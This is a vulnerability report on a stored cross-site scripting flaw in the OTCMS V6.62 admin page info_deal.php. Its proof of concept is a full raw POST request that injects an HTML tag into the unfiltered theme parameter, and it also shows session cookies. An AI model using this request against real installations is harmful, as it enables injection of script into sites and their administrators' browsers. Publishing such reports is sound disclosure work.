* **1、Vulnerability Description**

***
A background storage type xss vulnerability exists in the web application in otcms V6.62. Vulnerability URL: http://127.0.0.1/admin/OTCMS-php-v6.62/OTCMS_PHP_V6.62_20220820/admin/info_deal.php?mudi=add&nohrefStr=close , malicious xss statements can be inserted, and can be temporarily resolved by adding xss statements to filter the package.
* **2、Vulnerability Analysis**

***
In/OTCMS php v6.62/OTCMS_ PHP_ V6.62_ 20220820/admin/info_ deal.php? In mudi=add&nohrefStr=close
The&theme is not regularly filtered,
Adding malicious xss statements to the&theme parameter in the request can be used successfully to insert malicious xss statements

***
![image](https://user-images.githubusercontent.com/37207750/229050701-b77cf38d-28fe-4ee6-8827-5bd7b9a3b7e8.png)
* **3、Vulnerability Verification Process**
**POC**

***
POST /OTCMS-php-v6.62/OTCMS_PHP_V6.62_20220820/admin/info_deal.php?mudi=rev&nohrefStr=close HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:105.0) Gecko/20100101 Firefox/105.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Accept-Encoding: gzip, deflate
Content-Type: application/x-www-form-urlencoded
Content-Length: 1287
Origin: 
Connection: close
Referer:http://xxx.xxx.xxx.xxx//OTCMS-php-v6.62/OTCMS_PHP_V6.62_20220820/admin/info.php?mudi=rev&dataType=news&dataTypeCN=%E6%96%87%E7%AB%A0&dataMode=&dataModeStr=&dataID=7865&backURL=http%3A%2F%2F81.70.99.100%2FOTCMS-php-v6.62%2FOTCMS_PHP_V6.62_20220820%2Fadmin%2Finfo.php%3Fmudi%3Dmanage%26dataMode%3D%26dataModeStr%3D%26dataType%3Dnews%26dataTypeCN%3D%25E6%2596%2587%25E7%25AB%25A0%26dataType2%3D%26dataID%3D0%26menuID%3D351
Cookie: qmlll_memberInfo=BmFVAQdgXDQHalFvUTVQDl08ADdTbQpnBDACZlJgBmRabVI9ADIINFBjUDJVbVY0U2MFPwo0X2ICbwU8VjcMOwZlVWwHMFxnBzZRMlE4UD9dVwA%2BU2oKYgR%2FAjNSYwZjWiJSOgA3CCpQYVA%2BVWlWCFNiBToKM18wAnoFNVZlDHcGYVU%2BByFcYQc0UTxRb1A1XWQAPVNoCl8EuQK0UtUGt1q2UqgA4QiqUPFQ4FXPVodTtQWbCpk%3D; qmlll_memberRealName=%E8%B6%85%E7%BA%A7%E7%AE%A1%E7%90%86%E5%91%98; PHPSESSID=6kr4oscmg0qlpno37n9ts04g4f
Upgrade-Insecure-Requests: 1

dataID=7865&dataType=news&dataTypeCN=%E6%96%87%E7%AB%A0&dataMode=&dataModeStr=&backURL=http%3A%2F%2F81.70.99.100%2FOTCMS-php-v6.62%2FOTCMS_PHP_V6.62_20220820%2Fadmin%2Finfo.php%3Fmudi%3Dmanage%26dataMode%3D%26dataModeStr%3D%26dataType%3Dnews%26dataTypeCN%3D%25E6%2596%2587%25E7%25AB%25A0%26dataType2%3D%26dataID%3D0%26menuID%3D351&time=2023-01-16+13%3A43%3A07&**theme=123%3Cimg+src%3D1%3E**&source=&sourceItem=&writer=%E7%BD%91%E9%92%9BCMS&writerItem=%E7%BD%91%E9%92%9BCMS&webURL=&typeStr=announ&oldTabID=1&tabID=1&content=&imgDir=upFiles%2FinfoImg%2F&imgAdminDir=..%2FupFiles%2FinfoImg%2F&upImgStr=%7C%7C&pageNum=0&themeKey=&contentKey=...&isAudit=1&isNew=1&img=&fileNum=0&fileRnd1=VQPux&file1=&fileName1=&fileRnd2=dlASB&file2=&fileName2=&fileRnd3=bpLBi&file3=&fileName3=&fileRnd4=Hyydi&file4=&fileName4=&fileRnd5=Dg1Yj&file5=&fileName5=&fileRnd6=xpG1s&file6=&fileName6=&fileRnd7=fNm5j&file7=&fileName7=&fileRnd8=LhJNc&file8=&fileName8=&fileRnd9=Xxk46&file9=&fileName9=&topAddiID=0&addiID=0&voteMode=1&voteItem1=0&voteItem2=0&voteItem3=0&voteItem4=0&voteItem5=0&voteItem6=0&voteItem7=0&voteItem8=0&voteItem11=0&voteItem12=0&isMarkNews=1&isReply=1&readNum=124&state=1&wapState=1&isCheckUser=0&score1=0&score2=0&score3=0&userLevel=0&userLevelStr=&cutScore1=0&cutScore2=0&cutScore3=0&x=46&y=28

***
![image](https://user-images.githubusercontent.com/37207750/229051889-d13694b5-deed-43c1-abc6-1ffbe341fc7b.png)
